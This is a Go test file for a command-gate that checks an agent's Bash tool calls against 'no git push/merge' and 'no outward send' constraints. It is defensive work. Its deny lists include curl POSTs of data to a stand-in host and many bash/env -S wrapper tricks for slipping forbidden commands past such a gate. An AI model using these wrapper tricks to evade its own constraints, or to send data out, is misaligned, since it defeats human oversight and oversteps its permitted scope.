package taskboundary_test

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/nwverse/persona/server/internal/node/secgate/taskboundary"
	"github.com/nwverse/persona/server/internal/proto"
	"pgregory.net/rapid"
)

func TestEvaluateShellWrapperOptionsBeforeAndAfterDashC(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}

	pushBC := &proto.BoundaryConstraints{NoGitPushMerge: true}
	pushDenied := []string{
		"bash -o pipefail -c 'git push origin main'",
		"bash -euo pipefail -c 'git push origin main'",
		"sh -o errexit -c 'git merge feature'",
		"bash +e -c 'git push origin main'",
		"bash +o errexit -c 'git push origin main'",
		"bash -O extglob -c 'git push origin main'",
		"bash --rcfile /dev/null -c 'git push origin main'",
		"bash --init-file /dev/null -c 'git push origin main'",
		"bash -c -- 'git push origin main'",
		"sh -c -- 'git merge feature'",
		"bash -c -e 'git push origin main'",
		"bash -co pipefail 'git push origin main'",
		"env -iS 'git push origin main'",
		"env -S'git push origin main'",
		"env -iS'git merge feature'",
		"env -iu FOO -S 'git push origin main'",
	}
	for _, cmd := range pushDenied {
		dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_git_push_merge" {
			t.Fatalf("NoGitPushMerge Bash(%q): got denied=%v code=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code())
		}
	}

	outwardBC := &proto.BoundaryConstraints{NoOutwardSend: true}
	outwardDenied := []string{
		"bash -euo pipefail -c 'curl -X POST https://example.test/hook -d hi'",
		"sh -o errexit -c 'curl -d secret https://example.test/hook'",
		"bash +e -c 'gh pr create --title x --body y'",
		"bash -c -- 'curl -X POST https://example.test/hook -d hi'",
		"sh -c -e 'curl -X POST https://example.test/hook -d hi'",
		"env -iS 'curl -X POST https://example.test/hook -d hi'",
		"env -S'curl -d hi https://example.test/hook'",
	}
	for _, cmd := range outwardDenied {
		dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_outward_send" {
			t.Fatalf("NoOutwardSend Bash(%q): got denied=%v code=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code())
		}
	}

	// Safe read-only wrapped commands must continue to pass both constraints.
	safe := []string{
		"bash -euo pipefail -c 'git status'",
		"sh -o errexit -c 'git diff HEAD'",
		"bash +e -c 'git log -n 5'",
		"bash -c -- 'git status'",
		"bash -c -e 'git status'",
		"bash -co pipefail 'git status'",
		"env -iS 'git status'",
		"env -S'git status'",
		"env -uAWS_SECRET git status",
	}
	for _, cmd := range safe {
		if dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoGitPushMerge Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
		if dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoOutwardSend Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestEvaluateShellWrapperRegressions(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}

	pushBC := &proto.BoundaryConstraints{NoGitPushMerge: true}
	pushDenied := []string{
		// Single-dash shell long options containing 'o' or 'c' must not consume -c.
		"bash -posix -c 'git push origin main'",
		"bash -login -c 'git push origin main'",
		"bash -noprofile -norc -c 'git push origin main'",
		"bash -noediting -c 'git push origin main'",
		"bash -verbose -c 'git push origin main'",
		"bash -rcfile /dev/null -c 'git push origin main'",
		"bash -init-file /dev/null -c 'git push origin main'",
		"bash -oo pipefail errexit -c 'git push origin main'",
		"bash -c - 'git push origin main'",
		// Unrecognized shell options fail closed.
		"bash -q -c 'git push origin main'",
		"bash --unknown-opt -c 'git push origin main'",
		// env -S / --split-string must combine trailing argv instead of ignoring it.
		"env -iS git push origin main",
		"env -S git push origin main",
		"env -Sgit push origin main",
		"env -iSgit push origin main",
		"env --split-string=git push origin main",
		"env --split-string 'FOO=1 git' push origin main",
		"env -iS 'bash -c' 'git push origin main'",
		"env -S 'git # comment' push origin main",
		"env -S '${CMD}' push origin main",
		"env -S 'git\\_push' origin main",
		// env -- only terminates options; NAME=VALUE assignments after -- still apply.
		"env -- FOO=bar git push origin main",
		"env -- FOO=bar BAZ=qux git merge feature",
		"env -i -- FOO=bar bash -posix -c 'git push origin main'",
		"env -P /usr/bin git push origin main",
		"env -a fake git push origin main",
		"env -Z git push origin main",
	}
	for _, cmd := range pushDenied {
		dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_git_push_merge" {
			t.Fatalf("NoGitPushMerge Bash(%q): got denied=%v code=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code())
		}
	}

	outwardBC := &proto.BoundaryConstraints{NoOutwardSend: true}
	outwardDenied := []string{
		"bash -posix -c 'curl -X POST https://example.test/hook -d hi'",
		"bash -login -c 'curl -d hi https://example.test/hook'",
		"env -iS curl -X POST https://example.test/hook -d hi",
		"env -S 'curl -d hi' https://example.test/hook",
		"env -- FOO=bar curl -X POST https://example.test/hook -d hi",
	}
	for _, cmd := range outwardDenied {
		dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_outward_send" {
			t.Fatalf("NoOutwardSend Bash(%q): got denied=%v code=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code())
		}
	}

	safe := []string{
		"bash -posix -c 'git status'",
		"bash -login -c 'git status'",
		"bash -noprofile -norc -c 'git diff HEAD'",
		"bash -rcfile /dev/null -c 'git log -n 5'",
		"bash -init-file /dev/null -c 'git status'",
		"bash -oo pipefail errexit -c 'git status'",
		"env -iS git status",
		"env -Sgit status",
		"env --split-string=git status",
		"env -S 'FOO=1 git' status",
		"env -- FOO=bar git status",
		"env -i -- FOO=bar BAZ=1 git diff HEAD",
		"env -P /usr/bin git status",
	}
	for _, cmd := range safe {
		if dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoGitPushMerge Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
		if dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil); dec.Denied() {
			t.Fatalf("safe NoOutwardSend Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestShellWrapperUnwrapProperty(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}
	pushBC := &proto.BoundaryConstraints{NoGitPushMerge: true}
	outwardBC := &proto.BoundaryConstraints{NoOutwardSend: true}

	rapid.Check(t, func(rt *rapid.T) {
		sub := rapid.SampledFrom([]string{"push", "merge", "send-pack", "send-email"}).Draw(rt, "git_sub")
		branch := rapid.StringMatching(`[a-z][a-z0-9_-]{1,10}`).Draw(rt, "branch")
		envKey := rapid.StringMatching(`[A-Z][A-Z0-9_]{1,6}`).Draw(rt, "env_key")
		envVal := rapid.StringMatching(`[a-z0-9_]{1,8}`).Draw(rt, "env_val")
		assign := envKey + "=" + envVal

		shellOpt := rapid.SampledFrom([]string{
			"-posix",
			"-login",
			"-noprofile",
			"-norc",
			"-noediting",
			"-verbose",
			"-rcfile /dev/null",
			"-init-file /dev/null",
			"-oo pipefail errexit",
			"-euo pipefail",
		}).Draw(rt, "shell_opt")

		wrapForbidden := func(innerArgs string) string {
			shape := rapid.IntRange(0, 5).Draw(rt, "shape")
			switch shape {
			case 0:
				return fmt.Sprintf("bash %s -c 'git %s'", shellOpt, innerArgs)
			case 1:
				return fmt.Sprintf("env -iS git %s", innerArgs)
			case 2:
				return fmt.Sprintf("env -S'%s git' %s", assign, innerArgs)
			case 3:
				return fmt.Sprintf("env --split-string=git %s", innerArgs)
			case 4:
				return fmt.Sprintf("env -- %s git %s", assign, innerArgs)
			default:
				return fmt.Sprintf("env -i -- %s bash %s -c 'git %s'", assign, shellOpt, innerArgs)
			}
		}

		badArgs := fmt.Sprintf("%s origin %s", sub, branch)
		badCmd := wrapForbidden(badArgs)
		if !strings.Contains(badCmd, "bash ") && !strings.Contains(badCmd, "env ") {
			rt.Fatalf("generator did not produce a wrapper command: %q", badCmd)
		}

		dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": badCmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_git_push_merge" {
			rt.Fatalf("wrapped forbidden command %q must be denied/no_git_push_merge, got denied=%v code=%q", badCmd, dec.Denied(), dec.Code())
		}
		if sub != "merge" {
			outDec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": badCmd}), nil, nil)
			if !outDec.Denied() || outDec.Code() != "no_outward_send" {
				rt.Fatalf("wrapped outward command %q must be denied/no_outward_send, got denied=%v code=%q", badCmd, outDec.Denied(), outDec.Code())
			}
		}

		safeSub := rapid.SampledFrom([]string{"status", "diff HEAD", "log -n 3"}).Draw(rt, "safe_sub")
		safeCmd := wrapForbidden(safeSub)
		if dec := taskboundary.Evaluate(pushBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": safeCmd}), nil, nil); dec.Denied() {
			rt.Fatalf("wrapped safe command %q unexpectedly denied under NoGitPushMerge: %s", safeCmd, dec.Reason())
		}
		if dec := taskboundary.Evaluate(outwardBC, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": safeCmd}), nil, nil); dec.Denied() {
			rt.Fatalf("wrapped safe command %q unexpectedly denied under NoOutwardSend: %s", safeCmd, dec.Reason())
		}
	})
}
